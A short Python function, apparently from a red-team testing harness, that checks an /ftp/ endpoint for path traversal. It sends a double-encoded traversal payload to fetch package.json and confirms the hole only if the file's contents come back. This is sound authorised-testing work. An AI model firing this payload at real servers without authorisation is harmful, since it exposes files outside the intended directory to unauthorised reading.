from redteam.transport.client import TransportClient


def verify_ftp_path_traversal(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms path traversal on the /ftp/ endpoint only when a traversal
    payload returns content from OUTSIDE the ftp directory (not a redirect,
    not a 403) — never on a 200 status alone, since the server redirects
    unmatched routes back to the SPA shell with 200.
    """
    client = TransportClient(run_id)

    payload = "..%252f..%252fpackage.json"
    resp = client.request("GET", f"{base_url}/ftp/{payload}")

    body = resp.text
    # The server's own evidence that an extension allowlist blocks this:
    whitelist_enforced = "Only .md and .pdf files are allowed" in body

    confirmed = resp.status_code == 200 and '"name"' in body and '"version"' in body

    client.close()
    return {
        "confirmed": confirmed,
        "status_code": resp.status_code,
        "whitelist_enforced": whitelist_enforced,
        "body_preview": body[:300],
    }
